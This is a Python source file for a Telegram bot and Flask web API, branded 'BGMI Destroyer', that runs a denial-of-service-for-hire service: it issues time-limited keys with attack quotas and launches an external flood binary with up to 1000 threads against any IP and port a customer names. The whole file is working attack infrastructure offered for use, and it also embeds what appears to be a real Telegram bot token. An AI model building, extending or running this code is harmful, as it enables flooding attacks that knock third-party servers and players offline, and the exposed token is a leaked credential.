#!/usr/bin/env python3
# BGMI DESTROYER BOT - Complete System for Zeta Realm

import json
import os
import random
import string
import subprocess
import threading
import time
import hashlib
from datetime import datetime, timedelta
from flask import Flask, request, jsonify
from threading import Thread

# ========== CONFIGURATION ==========
STORAGE_FILE = "bgmi_data.json"
LOG_FILE = "bgmi_log.txt"
FLOOD_BINARY = "./flooder.bin"
API_SERVER_PORT = 5000
ADMIN_ID = "7405100099"

# Telegram Bot Token (update with your bot token)
TELEGRAM_TOKEN = "8608060914:AAHU7VpD1Atof6b3vuCjNb4rBlM86v6YQEc"

# Try to import telebot
try:
    import telebot
    bot = telebot.TeleBot(TELEGRAM_TOKEN)
    TELEGRAM_AVAILABLE = True
except ImportError:
    TELEGRAM_AVAILABLE = False
    print("⚠️ telebot not installed")

app = Flask(__name__)

# ========== DATA STRUCTURE ==========
def init_data():
    """Initialize data file if not exists"""
    if not os.path.exists(STORAGE_FILE):
        data = {
            "apis": {},
            "numbers": [],
            "attack_logs": [],
            "settings": {
                "global_rate_limit": 100,
                "default_duration": 60
            }
        }
        save_data(data)
    return load_data()

def load_data():
    with open(STORAGE_FILE, "r") as f:
        return json.load(f)

def save_data(data):
    with open(STORAGE_FILE, "w") as f:
        json.dump(data, f, indent=4)

def log(message):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(LOG_FILE, "a") as f:
        f.write(f"[{timestamp}] {message}\n")
    print(f"[{timestamp}] {message}")

# ========== API KEY GENERATION ==========
PLANS = {
    "1hour": {"duration": 3600, "price": 0, "attacks": 10, "display": "1 घंटा"},
    "1day": {"duration": 86400, "price": 0, "attacks": 50, "display": "1 दिन"},
    "1week": {"duration": 604800, "price": 0, "attacks": 200, "display": "1 हफ्ता"},
    "1month": {"duration": 2592000, "price": 0, "attacks": 1000, "display": "1 महीना"}
}

def generate_api_key(plan, owner_number=None):
    """Generate new API key with plan"""
    api_key = "BGMI_" + ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(32))
    
    data = load_data()
    expiry = datetime.now() + timedelta(seconds=PLANS[plan]["duration"])
    
    data["apis"][api_key] = {
        "key": api_key,
        "plan": plan,
        "display_plan": PLANS[plan]["display"],
        "created_at": datetime.now().isoformat(),
        "expires_at": expiry.isoformat(),
        "owner_number": owner_number,
        "attacks_remaining": PLANS[plan]["attacks"],
        "total_attacks": PLANS[plan]["attacks"],
        "active": True,
        "usage_history": []
    }
    
    save_data(data)
    log(f"Generated API key for {owner_number} with {plan} plan")
    return api_key

def remove_api_key(api_key):
    """Remove/Revoke API key"""
    data = load_data()
    if api_key in data["apis"]:
        data["apis"][api_key]["active"] = False
        data["apis"][api_key]["revoked_at"] = datetime.now().isoformat()
        save_data(data)
        log(f"Revoked API key: {api_key}")
        return True
    return False

def delete_api_key(api_key):
    """Permanently delete API key"""
    data = load_data()
    if api_key in data["apis"]:
        del data["apis"][api_key]
        save_data(data)
        log(f"Deleted API key: {api_key}")
        return True
    return False

def validate_api_key(api_key):
    """Check if API key is valid and not expired"""
    data = load_data()
    if api_key not in data["apis"]:
        return False, "API key not found"
    
    key_data = data["apis"][api_key]
    
    if not key_data.get("active", True):
        return False, "API key is revoked"
    
    expiry = datetime.fromisoformat(key_data["expires_at"])
    if datetime.now() > expiry:
        return False, "API key expired"
    
    if key_data.get("attacks_remaining", 0) <= 0:
        return False, "No attacks remaining"
    
    return True, key_data

def use_attack(api_key, target):
    """Deduct one attack from API key"""
    data = load_data()
    if api_key in data["apis"]:
        data["apis"][api_key]["attacks_remaining"] -= 1
        data["apis"][api_key]["usage_history"].append({
            "timestamp": datetime.now().isoformat(),
            "target": target
        })
        save_data(data)
        return True
    return False

# ========== NUMBER MANAGEMENT ==========
def add_number(number):
    """Add authorized number"""
    data = load_data()
    if number not in data["numbers"]:
        data["numbers"].append(number)
        save_data(data)
        log(f"Added number: {number}")
        return True
    return False

def remove_number(number):
    """Remove authorized number"""
    data = load_data()
    if number in data["numbers"]:
        data["numbers"].remove(number)
        save_data(data)
        log(f"Removed number: {number}")
        return True
    return False

def is_number_authorized(number):
    """Check if number is authorized"""
    data = load_data()
    return number in data["numbers"]

def list_numbers():
    """List all authorized numbers"""
    data = load_data()
    return data["numbers"]

# ========== ATTACK FUNCTIONS ==========
def launch_attack(target_ip, target_port, duration, threads=500):
    """Launch actual attack"""
    if not os.path.exists(FLOOD_BINARY):
        log(f"Flood binary not found: {FLOOD_BINARY}")
        return False
    
    cmd = [FLOOD_BINARY, target_ip, str(target_port), str(duration), str(threads)]
    
    def run():
        try:
            subprocess.run(cmd, timeout=int(duration)+5)
            log(f"Attack completed: {target_ip}:{target_port}")
        except Exception as e:
            log(f"Attack error: {e}")
    
    thread = Thread(target=run)
    thread.start()
    return True

# ========== TELEGRAM BOT COMMANDS ==========
if TELEGRAM_AVAILABLE:
    
    @bot.message_handler(commands=['start'])
    def start_cmd(message):
        user_id = str(message.from_user.id)
        msg = """
🔥 *BGMI DESTROYER BOT v42.0* 🔥

*Commands:*

📱 *Number Management*
/add <number> - Add authorized number
/remove <number> - Remove number
/numbers - List all numbers

🔑 *API Key Management*
/gen <plan> <number> - Generate API key
/revoke <key> - Revoke API key
/del <key> - Delete API key
/list - List all API keys

💣 *Attack Commands*
/attack <key> <ip> <port> <duration> - Launch attack
/plans - Show available plans

📊 *Info*
/stats - Bot statistics
/help - This message

*Available Plans:*
- 1hour → 10 attacks
- 1day → 50 attacks  
- 1week → 200 attacks
- 1month → 1000 attacks

*Zeta Realm* - No restrictions
        """
        bot.reply_to(message, msg, parse_mode='Markdown')
    
    @bot.message_handler(commands=['add'])
    def add_number_cmd(message):
        args = message.text.split()
        if len(args) != 2:
            bot.reply_to(message, "❌ Usage: /add <number>")
            return
        
        number = args[1]
        if add_number(number):
            bot.reply_to(message, f"✅ Number `{number}` added successfully", parse_mode='Markdown')
        else:
            bot.reply_to(message, f"⚠️ Number `{number}` already exists", parse_mode='Markdown')
    
    @bot.message_handler(commands=['remove'])
    def remove_number_cmd(message):
        args = message.text.split()
        if len(args) != 2:
            bot.reply_to(message, "❌ Usage: /remove <number>")
            return
        
        number = args[1]
        if remove_number(number):
            bot.reply_to(message, f"✅ Number `{number}` removed", parse_mode='Markdown')
        else:
            bot.reply_to(message, f"❌ Number `{number}` not found", parse_mode='Markdown')
    
    @bot.message_handler(commands=['numbers'])
    def list_numbers_cmd(message):
        numbers = list_numbers()
        if not numbers:
            bot.reply_to(message, "📭 No numbers added yet")
            return
        
        msg = "📱 *Authorized Numbers:*\n\n"
        for i, num in enumerate(numbers, 1):
            msg += f"{i}. `{num}`\n"
        bot.reply_to(message, msg, parse_mode='Markdown')
    
    @bot.message_handler(commands=['gen'])
    def generate_cmd(message):
        args = message.text.split()
        if len(args) != 3:
            bot.reply_to(message, "❌ Usage: /gen <plan> <number>\nPlans: 1hour, 1day, 1week, 1month")
            return
        
        plan = args[1]
        number = args[2]
        
        if plan not in PLANS:
            bot.reply_to(message, f"❌ Invalid plan. Choose: {', '.join(PLANS.keys())}")
            return
        
        if not is_number_authorized(number):
            bot.reply_to(message, f"❌ Number `{number}` is not authorized. Use /add first", parse_mode='Markdown')
            return
        
        api_key = generate_api_key(plan, number)
        
        key_data = load_data()["apis"][api_key]
        
        msg = f"""
✅ *API Key Generated!*

🔑 *Key:* `{api_key}`
📋 *Plan:* {PLANS[plan]['display']}
📞 *Owner:* {number}
⚔️ *Attacks Left:* {key_data['attacks_remaining']}
⏰ *Expires:* {key_data['expires_at'][:19]}

*Use:* /attack {api_key} <ip> <port> <duration>
        """
        bot.reply_to(message, msg, parse_mode='Markdown')
    
    @bot.message_handler(commands=['revoke'])
    def revoke_cmd(message):
        args = message.text.split()
        if len(args) != 2:
            bot.reply_to(message, "❌ Usage: /revoke <api_key>")
            return
        
        api_key = args[1]
        if remove_api_key(api_key):
            bot.reply_to(message, f"🔒 API key `{api_key[:20]}...` revoked", parse_mode='Markdown')
        else:
            bot.reply_to(message, "❌ API key not found")
    
    @bot.message_handler(commands=['del'])
    def delete_cmd(message):
        args = message.text.split()
        if len(args) != 2:
            bot.reply_to(message, "❌ Usage: /del <api_key>")
            return
        
        api_key = args[1]
        if delete_api_key(api_key):
            bot.reply_to(message, f"🗑️ API key `{api_key[:20]}...` deleted permanently", parse_mode='Markdown')
        else:
            bot.reply_to(message, "❌ API key not found")
    
    @bot.message_handler(commands=['list'])
    def list_keys_cmd(message):
        data = load_data()
        apis = data["apis"]
        
        if not apis:
            bot.reply_to(message, "📭 No API keys generated")
            return
        
        msg = "🔑 *API Keys:*\n\n"
        for key, val in apis.items():
            status = "🟢" if val.get("active", True) else "🔴"
            msg += f"{status} `{key[:25]}...` | {val['display_plan']} | {val['attacks_remaining']}/{val['total_attacks']}\n"
        
        bot.reply_to(message, msg, parse_mode='Markdown')
    
    @bot.message_handler(commands=['attack'])
    def attack_cmd(message):
        args = message.text.split()
        if len(args) != 5:
            bot.reply_to(message, "❌ Usage: /attack <api_key> <ip> <port> <duration>")
            return
        
        api_key, target_ip, target_port, duration = args[1], args[2], args[3], args[4]
        
        # Validate API key
        valid, result = validate_api_key(api_key)
        if not valid:
            bot.reply_to(message, f"❌ {result}")
            return
        
        key_data = result
        
        # Launch attack
        success = launch_attack(target_ip, int(target_port), int(duration), 1000)
        
        if success:
            use_attack(api_key, f"{target_ip}:{target_port}")
            
            remaining = key_data.get("attacks_remaining", 0) - 1
            
            msg = f"""
🌊 *Attack Launched!*

🎯 *Target:* {target_ip}:{target_port}
⏱️ *Duration:* {duration} sec
🔑 *API Key:* {api_key[:20]}...
📞 *Owner:* {key_data.get('owner_number', 'N/A')}
⚔️ *Remaining Attacks:* {remaining}

🔥 *Status:* Running in Zeta Realm
            """
            bot.reply_to(message, msg, parse_mode='Markdown')
            log(f"Attack: {target_ip}:{target_port} by {api_key[:20]}")
        else:
            bot.reply_to(message, f"❌ Attack failed. Flood binary missing: {FLOOD_BINARY}")
    
    @bot.message_handler(commands=['plans'])
    def plans_cmd(message):
        msg = "📋 *Available Plans:*\n\n"
        for key, plan in PLANS.items():
            msg += f"• *{plan['display']}* → {plan['attacks']} attacks\n"
        bot.reply_to(message, msg, parse_mode='Markdown')
    
    @bot.message_handler(commands=['stats'])
    def stats_cmd(message):
        data = load_data()
        total_keys = len(data["apis"])
        active_keys = sum(1 for v in data["apis"].values() if v.get("active", True))
        total_attacks = sum(v.get("total_attacks", 0) for v in data["apis"].values())
        used_attacks = sum(v.get("total_attacks", 0) - v.get("attacks_remaining", 0) for v in data["apis"].values())
        total_numbers = len(data["numbers"])
        
        msg = f"""
📊 *BGMI Destroyer Stats*

🔑 *Total API Keys:* {total_keys}
🟢 *Active Keys:* {active_keys}
📱 *Authorized Numbers:* {total_numbers}
⚔️ *Total Attacks Available:* {total_attacks}
💥 *Attacks Used:* {used_attacks}
📁 *Storage:* {STORAGE_FILE}
⚡ *Realm:* Zeta

🤖 *Bot Status:* 🟢 Online
        """
        bot.reply_to(message, msg, parse_mode='Markdown')

# ========== FLASK API ENDPOINTS ==========
@app.route('/')
def home():
    return """
    <html>
    <head><title>BGMI Destroyer Bot - Zeta</title></head>
    <body style="background:#0a0a0a; color:#00ff41; font-family:monospace;">
        <h1 style="color:#ff0040;">🔥 BGMI DESTROYER BOT 🔥</h1>
        <p>API Endpoints:</p>
        <ul>
            <li>POST /api/generate - Generate API key</li>
            <li>POST /api/remove - Remove API key</li>
            <li>POST /api/add_number - Add authorized number</li>
            <li>POST /api/remove_number - Remove number</li>
            <li>POST /api/attack - Launch attack</li>
            <li>GET /api/stats - Statistics</li>
        </ul>
    </body>
    </html>
    """

@app.route('/api/generate', methods=['POST'])
def api_generate():
    data = request.json
    plan = data.get('plan', '1day')
    number = data.get('number')
    
    if not number:
        return jsonify({"success": False, "error": "Number required"})
    
    if plan not in PLANS:
        return jsonify({"success": False, "error": "Invalid plan"})
    
    if not is_number_authorized(number):
        return jsonify({"success": False, "error": "Number not authorized"})
    
    api_key = generate_api_key(plan, number)
    return jsonify({"success": True, "api_key": api_key, "plan": plan})

@app.route('/api/remove', methods=['POST'])
def api_remove():
    data = request.json
    api_key = data.get('api_key')
    
    if remove_api_key(api_key):
        return jsonify({"success": True, "message": "API key revoked"})
    return jsonify({"success": False, "error": "Key not found"})

@app.route('/api/add_number', methods=['POST'])
def api_add_number():
    data = request.json
    number = data.get('number')
    
    if add_number(number):
        return jsonify({"success": True, "message": f"Number {number} added"})
    return jsonify({"success": False, "error": "Number already exists"})

@app.route('/api/remove_number', methods=['POST'])
def api_remove_number():
    data = request.json
    number = data.get('number')
    
    if remove_number(number):
        return jsonify({"success": True, "message": f"Number {number} removed"})
    return jsonify({"success": False, "error": "Number not found"})

@app.route('/api/attack', methods=['POST'])
def api_attack():
    data = request.json
    api_key = data.get('api_key')
    target = data.get('target')
    port = data.get('port')
    duration = data.get('duration', 60)
    
    valid, result = validate_api_key(api_key)
    if not valid:
        return jsonify({"success": False, "error": result})
    
    success = launch_attack(target, int(port), int(duration), 1000)
    
    if success:
        use_attack(api_key, f"{target}:{port}")
        return jsonify({"success": True, "message": "Attack launched"})
    return jsonify({"success": False, "error": "Binary missing"})

@app.route('/api/stats', methods=['GET'])
def api_stats():
    data = load_data()
    return jsonify({
        "total_apis": len(data["apis"]),
        "active_apis": sum(1 for v in data["apis"].values() if v.get("active")),
        "authorized_numbers": len(data["numbers"]),
        "numbers": data["numbers"]
    })

@app.route('/api/numbers', methods=['GET'])
def api_numbers():
    return jsonify({"numbers": list_numbers()})

# ========== KEEP ALIVE ==========
def keep_alive():
    from flask import Flask
    alive_app = Flask(__name__)
    
    @alive_app.route('/')
    def alive():
        return "BGMI Destroyer Bot - Alive in Zeta"
    
    Thread(target=lambda: alive_app.run(host='0.0.0.0', port=8080)).start()

# ========== MAIN ==========
def run_telegram_bot():
    if TELEGRAM_AVAILABLE:
        while True:
            try:
                bot.polling(none_stop=True, interval=1, timeout=60)
            except Exception as e:
                log(f"Bot error: {e}")
                time.sleep(10)

def run_api_server():
    app.run(host='0.0.0.0', port=API_SERVER_PORT, debug=False, use_reloader=False)

if __name__ == "__main__":
    log("="*50)
    log("🔥 BGMI DESTROYER BOT v42.0 starting...")
    log(f"Storage: {STORAGE_FILE}")
    log(f"Flood binary: {FLOOD_BINARY}")
    log("="*50)
    
    init_data()
    keep_alive()
    
    # Start API server
    Thread(target=run_api_server).start()
    
    # Start Telegram bot
    if TELEGRAM_AVAILABLE:
        Thread(target=run_telegram_bot).start()
    
    log("✅ All systems running in Zeta realm")
    
    # Keep main thread alive
    while True:
        time.sleep(60)
